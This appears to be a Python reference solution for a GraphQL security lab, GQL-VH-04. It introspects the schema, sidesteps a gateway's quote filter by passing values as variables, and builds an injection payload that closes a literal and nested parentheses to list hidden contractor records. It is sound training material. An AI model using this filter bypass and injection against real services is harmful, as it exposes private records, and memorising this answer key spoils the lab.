#!/usr/bin/env python3
"""GQL-VH-04 reference solution: employee search, three levels of nested filters.

1. Introspection: Query.employeeSearch(where: EmployeeSearchWhere!). Its top-level fields are enums; its or field is
   a list of EmployeeSearchCondition, whose title and skill are TextCondition objects (equals or contains).
2. The API gateway refuses a quotation mark anywhere in the query text, but it reads the text only: a value sent as a
   variable (or written as \\u0027 in a GraphQL string) reaches the service with its quote.
3. A quote in each of the four text conditions, sent as a variable: only or[].title.contains breaks the search
   ("The search could not be run."); the others are bound.
4. The value is case-folded (text conditions ignore case) and limited to 32 characters, and it sits inside two
   groups of parentheses. Close the literal and k parentheses, then open k again: with k = 3 the condition
   @listed='false' stands outside the listed check, and the search returns the unlisted contractors, Zara Haddad
   (E1197) among them.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import json
import os
import re
import sys
import urllib.error
import urllib.request

LAB = "GQL-VH-04"
USERNAME = "jordan.reyes"
TARGET = "E1197"
MAX_TEXT = 32


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.requests = 0

    def post(self, path, body, content_type):
        headers = {"Content-Type": content_type, "Accept": "application/json"}
        if self.token:
            headers["Authorization"] = f"Bearer {self.token}"
        req = urllib.request.Request(self.base + path, data=body.encode("utf-8"), method="POST", headers=headers)
        self.requests += 1
        try:
            with urllib.request.urlopen(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")

    def graphql(self, query, variables=None):
        body = {"query": query}
        if variables is not None:
            body["variables"] = variables
        status, text = self.post("/graphql", json.dumps(body), "application/json")
        try:
            return json.loads(text)
        except ValueError:
            finish(False, reason=f"/graphql did not answer JSON (HTTP {status})")


def named(field):
    """The named type of an argument or input field, under any NON_NULL and LIST wrappers."""
    type_ref = field["type"]
    while type_ref.get("ofType"):
        type_ref = type_ref["ofType"]
    return type_ref["name"]


TYPE_REF = "type { kind name ofType { kind name ofType { kind name ofType { kind name } } } }"


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    api = Client(args.url)
    status, text = api.post("/api/auth/token", f"<tokenRequest><username>{USERNAME}</username><password>"
                                               f"{args.password}</password></tokenRequest>", "application/xml")
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"no API token (HTTP {status})")
    api.token = token.group(1)

    # Step 1: introspection, from the query field down to the text conditions.
    def input_fields(name):
        reply = api.graphql(f'{{ __type(name: "{name}") {{ inputFields {{ name {TYPE_REF} }} }} }}')
        fields = ((reply.get("data") or {}).get("__type") or {}).get("inputFields")
        if not fields:
            finish(False, reason=f"introspection does not describe {name}")
        return {f["name"]: f for f in fields}

    reply = api.graphql(f"{{ __schema {{ queryType {{ fields {{ name args {{ name {TYPE_REF} }} }} }} }} }}")
    query_fields = {f["name"]: f for f in reply["data"]["__schema"]["queryType"]["fields"]}
    if "employeeSearch" not in query_fields:
        finish(False, reason="no employeeSearch field on /graphql")
    where_type = named(query_fields["employeeSearch"]["args"][0])
    where = input_fields(where_type)
    condition_type = named(where["or"])
    condition = input_fields(condition_type)
    text_type = named(condition["title"])
    tests = sorted(input_fields(text_type))
    log(f"employeeSearch(where: {where_type}): {sorted(where)}; or: [{condition_type}] {sorted(condition)}; "
        f"{text_type} {tests}")

    query = f"query($w: {where_type}!) {{ employeeSearch(where: $w) {{ id displayName title }} }}"

    def search(field, test, value):
        return api.graphql(query, {"w": {"or": [{field: {test: value}}]}})

    # Step 2: the gateway's rule reads the query text only.
    inline = api.graphql('{ employeeSearch(where: {or: [{title: {contains: "o\'brien"}}]}) { id } }')
    blocked = ((inline.get("errors") or [{}])[0].get("extensions") or {}).get("code")
    log(f"a quote in the query text: {blocked}; the same value as a variable reaches the service")

    # Step 3: which condition breaks on a quote?
    injectable = None
    for field in sorted(condition):
        for test in tests:
            reply = search(field, test, "zz'")
            code = ((reply.get("errors") or [{}])[0].get("extensions") or {}).get("code")
            log(f"or[].{field}.{test} = zz' -> {code or 'no error'}")
            if code == "QUERY_ERROR":
                injectable = (field, test)
    if not injectable:
        finish(False, reason="no condition reacts to a quote: the search is not injectable")
    field, test = injectable

    # Step 4: close the literal and the groups around it; the value is case-folded and at most 32 characters.
    for depth in range(1, 6):
        payload = "zz'" + ")" * depth + " or " + "(" * depth + "@listed='false"
        if len(payload) > MAX_TEXT:
            break
        reply = search(field, test, payload)
        rows = (reply.get("data") or {}).get("employeeSearch") or []
        log(f"depth {depth}: {payload!r} -> {len(rows)} colleagues" + (" (error)" if reply.get("errors") else ""))
        found = next((row for row in rows if row["id"] == TARGET), None)
        if found:
            finish(True, payload=payload, record=found, colleagues=len(rows), requests=api.requests)
    finish(False, reason="the payload did not reach the unlisted records")


if __name__ == "__main__":
    main()
